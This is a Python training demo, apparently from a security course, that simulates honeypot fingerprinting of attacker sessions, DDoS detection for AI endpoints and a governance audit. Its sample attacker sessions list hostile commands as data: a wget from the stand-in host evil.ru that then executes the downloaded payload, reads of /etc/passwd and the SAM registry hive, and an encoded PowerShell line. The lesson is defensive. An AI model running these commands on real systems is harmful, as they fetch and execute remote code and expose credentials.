#!/usr/bin/env python3
"""
SecAI+ CY0-001 | Episode 45 Demo
Honeypots and DDoS Automation
──────────────────────────────
Simulates: AI honeypot behavioral fingerprinting of attacker TTPs,
algorithmic complexity DDoS detection against AI endpoints,
behavioral traffic analysis for adaptive DDoS mitigation,
and governance checks for both technologies.
"""

import time, statistics, random
from collections import defaultdict

RESET  = "\033[0m";  BOLD   = "\033[1m"
TEAL   = "\033[36m"; BLUE   = "\033[34m"
GREEN  = "\033[32m"; YELLOW = "\033[33m"
RED    = "\033[31m"; GREY   = "\033[90m"

def banner(t):
    w = 68
    print(f"\n{BOLD}{TEAL}{'─'*w}\n  {t}\n{'─'*w}{RESET}")

def show(label, status, detail=""):
    icons = {"ALERT":f"{RED}[ALERT]{RESET}", "TTP":f"{TEAL}[TTP]{RESET}",
             "BLOCK":f"{RED}[BLOCK]{RESET}", "ALLOW":f"{GREEN}[ALLOW]{RESET}",
             "PASS":f"{GREEN}[PASS]{RESET}", "FAIL":f"{RED}[FAIL]{RESET}",
             "WARN":f"{YELLOW}[WARN]{RESET}", "INFO":f"{BLUE}[INFO]{RESET}"}
    icon = icons.get(status, icons["INFO"])
    print(f"  {icon}  {label:<46}  {GREY}{detail}{RESET}")
    time.sleep(0.04)

def section(t):
    print(f"\n{BOLD}{BLUE}▶  {t}{RESET}")

banner("SecAI+  |  Episode 45  |  Honeypots & DDoS Automation")

# ─── 1. AI Honeypot Behavioral Fingerprinting ─────────────────────────────
section("Module 1 — AI Honeypot: Attacker TTP Fingerprinting")

print(f"  {GREY}Honeypot presents convincing simulation of prod environment...{RESET}\n")

ATTACKER_SESSIONS = [
    {
        "session_id": "ATK-001",
        "source_ip": "185.220.101.5",
        "commands": [
            ("whoami",                   "T1033 — System Owner/User Discovery"),
            ("uname -a",                 "T1082 — System Information Discovery"),
            ("cat /etc/passwd",          "T1003 — Credential Access / OS Credential Dumping"),
            ("find / -perm -4000 2>/dev/null", "T1548 — Abuse Elevation Control Mechanism"),
            ("wget http://evil.ru/payload.sh", "T1105 — Ingress Tool Transfer"),
            ("chmod +x payload.sh && ./payload.sh","T1059 — Command and Scripting Interpreter"),
        ],
        "tools_dropped": ["linpeas.sh", "payload.sh"],
        "lateral_attempts": ["ssh alice@10.0.1.15","ssh bob@10.0.1.20"],
    },
    {
        "session_id": "ATK-002",
        "source_ip": "203.0.113.42",
        "commands": [
            ("net user",                 "T1087 — Account Discovery"),
            ("net localgroup administrators","T1069 — Permission Groups Discovery"),
            ("powershell -enc JABjAD...", "T1059.001 — PowerShell"),
            ("reg query HKLM\\SAM",      "T1012 — Query Registry"),
        ],
        "tools_dropped": ["mimikatz.exe"],
        "lateral_attempts": ["net use \\\\10.0.2.5\\C$"],
    },
]

all_ttps = []
for session in ATTACKER_SESSIONS:
    print(f"  {BOLD}Session {session['session_id']} from {session['source_ip']}{RESET}")
    print(f"  {GREY}Honeypot response: simulating real Linux/Windows environment...{RESET}")
    for cmd, ttp in session["commands"]:
        show(f"CMD: {cmd[:38]}", "TTP", ttp)
        all_ttps.append(ttp.split(" — ")[0])

    print(f"  {YELLOW}Tools dropped: {session['tools_dropped']}{RESET}")
    print(f"  {RED}Lateral movement attempts: {session['lateral_attempts']}{RESET}")

    # TTP intelligence generated
    print(f"\n  {TEAL}TTP Intelligence Report:{RESET}")
    ttp_set = list(set(t.split(" — ")[0] for _, t in session["commands"]))
    for ttp in ttp_set:
        desc = next(t.split(" — ")[1] for _, t in session["commands"] if ttp in t)
        show(f"  {ttp}", "INFO", desc)
    print()
    time.sleep(0.05)

print(f"  {GREEN}{BOLD}Honeypot value: attacker revealed full toolkit and methodology "
      f"— {len(set(all_ttps))} unique ATT&CK techniques documented{RESET}")

# ─── 2. Algorithmic Complexity DDoS Against AI ────────────────────────────
section("Module 2 — Algorithmic Complexity Attack Detection")

BASELINE_LATENCY_MS = 85    # normal inference latency
COMPLEXITY_THRESHOLD = 3.0  # x baseline = attack signal

REQUESTS = [
    {"id": "R001", "user": "alice",    "tokens": 210,  "latency_ms": 88,   "pattern": "normal"},
    {"id": "R002", "user": "bob",      "tokens": 185,  "latency_ms": 82,   "pattern": "normal"},
    {"id": "R003", "user": "attacker", "tokens": 4096, "latency_ms": 1840, "pattern": "complexity_attack"},
    {"id": "R004", "user": "attacker", "tokens": 4096, "latency_ms": 1920, "pattern": "complexity_attack"},
    {"id": "R005", "user": "carol",    "tokens": 240,  "latency_ms": 91,   "pattern": "normal"},
    {"id": "R006", "user": "attacker", "tokens": 3800, "latency_ms": 1750, "pattern": "complexity_attack"},
    {"id": "R007", "user": "dave",     "tokens": 195,  "latency_ms": 86,   "pattern": "normal"},
    {"id": "R008", "user": "attacker", "tokens": 4096, "latency_ms": 1980, "pattern": "complexity_attack"},
]

attack_count = 0
for req in REQUESTS:
    ratio = req["latency_ms"] / BASELINE_LATENCY_MS
    is_attack = ratio >= COMPLEXITY_THRESHOLD
    if is_attack: attack_count += 1
    col = RED if is_attack else GREEN
    show(f"{req['id']} user={req['user']:<10} tokens={req['tokens']:>5}",
         "ALERT" if is_attack else "ALLOW",
         f"latency={req['latency_ms']}ms  ratio={col}{ratio:.1f}x{RESET}  "
         f"{'→ BLOCKING: algorithmic complexity attack' if is_attack else 'normal'}")

print(f"\n  {RED}Attacks detected: {attack_count}{RESET}  "
      f"{GREEN}Legitimate requests: {len(REQUESTS)-attack_count}{RESET}")
print(f"  {GREY}Connection to Domain 2: token ceilings + rate limits would have prevented resource exhaustion{RESET}")

# ─── 3. AI DDoS Mitigation: Behavioral Traffic Analysis ───────────────────
section("Module 3 — Behavioral Traffic Analysis for DDoS Mitigation")

TRAFFIC_BASELINE = {
    "req_per_sec":    45,    "std_rps": 12,
    "unique_ips_min": 200,   "pct_known_ua": 0.82,
    "geo_diversity":  0.75,
}

TRAFFIC_WINDOWS = [
    {"window": "T+0m",  "rps": 48,   "unique_ips": 220, "pct_known_ua": 0.81, "geo_div": 0.74, "phase": "baseline"},
    {"window": "T+5m",  "rps": 95,   "unique_ips": 180, "pct_known_ua": 0.61, "geo_div": 0.52, "phase": "attack_start"},
    {"window": "T+10m", "rps": 2400, "unique_ips": 28,  "pct_known_ua": 0.08, "geo_div": 0.12, "phase": "peak_attack"},
    {"window": "T+15m", "rps": 1800, "unique_ips": 35,  "pct_known_ua": 0.11, "geo_div": 0.15, "phase": "adaptive_variant"},
    {"window": "T+20m", "rps": 52,   "unique_ips": 215, "pct_known_ua": 0.80, "geo_div": 0.73, "phase": "post_mitigation"},
]

def traffic_anomaly_score(w: dict) -> float:
    score = 0.0
    rps_z = abs(w["rps"] - TRAFFIC_BASELINE["req_per_sec"]) / TRAFFIC_BASELINE["std_rps"]
    score += min(rps_z * 0.04, 0.50)
    if w["pct_known_ua"] < 0.50: score += 0.25
    if w["geo_div"] < 0.40:      score += 0.20
    if w["unique_ips"] < 50:     score += 0.15
    return min(score, 1.0)

print(f"  {'Window':<10} {'RPS':>6} {'IPs':>5} {'KnownUA':>8} {'GeoDiv':>7} {'AnomalyScore':>13} {'Action'}")
print(f"  {'─'*10} {'─'*6} {'─'*5} {'─'*8} {'─'*7} {'─'*13} {'─'*20}")
for w in TRAFFIC_WINDOWS:
    score = traffic_anomaly_score(w)
    action = "BLOCK + THROTTLE" if score > 0.60 else ("MONITOR" if score > 0.25 else "ALLOW")
    col    = RED if score > 0.60 else (YELLOW if score > 0.25 else GREEN)
    print(f"  {w['window']:<10} {w['rps']:>6} {w['unique_ips']:>5} "
          f"{w['pct_known_ua']:>8.0%} {w['geo_div']:>7.2f} "
          f"{col}{score:>13.3f}{RESET} {col}{action}{RESET}")
    time.sleep(0.05)

# ─── 4. Governance Checks ─────────────────────────────────────────────────
section("Governance Audit: Honeypots and DDoS Controls")

GOVERNANCE = [
    ("Honeypot legal authorization documented",     True),
    ("Honeypot jurisdiction review completed",       True),
    ("Honeypot data handling policy defined",        False),  # gap!
    ("TI sharing agreements in place (ISACs)",       True),
    ("DDoS mitigation false positive SLA defined",   True),
    ("Legitimate user impact monitored during attack",True),
    ("DDoS mitigation bypass procedure documented",  False),  # gap!
]

for label, ok in GOVERNANCE:
    show(label[:52], "PASS" if ok else "FAIL",
         "compliant" if ok else "GOVERNANCE GAP")

banner("Episode 45 Summary")
print(f"  AI honeypot sessions fingerprinted: {len(ATTACKER_SESSIONS)}")
print(f"  ATT&CK techniques documented: {len(set(all_ttps))}")
print(f"  Algorithmic complexity attacks detected: {attack_count}")
print(f"  DDoS windows mitigated: {sum(1 for w in TRAFFIC_WINDOWS if traffic_anomaly_score(w)>0.60)}")

print(f"\n{BOLD}{TEAL}Exam Key Concepts — Episode 45{RESET}")
for c, n in [
    ("AI honeypot value",      "Sustained engagement → full TTP disclosure + behavioral fingerprinting"),
    ("Algorithmic complexity", "Craft AI inputs to maximize compute — connects to Domain 2 token governance"),
    ("Behavioral mitigation",  "Traffic analysis + dynamic thresholds — defeats adaptive attack signatures"),
    ("Honeypot governance",    "Legal authorization + jurisdiction review + data handling policy required"),
    ("DDoS governance",        "False positive SLA + legitimate user impact monitoring required"),
]:
    print(f"  {TEAL}•{RESET}  {BOLD}{c:<26}{RESET}  {GREY}{n}{RESET}")

print(f"""
{BOLD}{'─'*68}
Try It — Student Exercise
{'─'*68}{RESET}
1. Add a new attacker session using only T1078 (Valid Accounts) — 
   what does this TTP profile suggest about the attack phase?

2. Lower COMPLEXITY_THRESHOLD to 2.0 — which additional requests
   get flagged? Consider the false positive trade-off.

3. Add a traffic window at T+12m where rps=2600 but geo_div=0.70
   (botnet using diverse geography) — how does the anomaly score change?

4. Fix the governance gaps: add data handling policy and bypass procedure.
{GREY}SecAI+ | CY0-001 | Episode 45{RESET}
""")
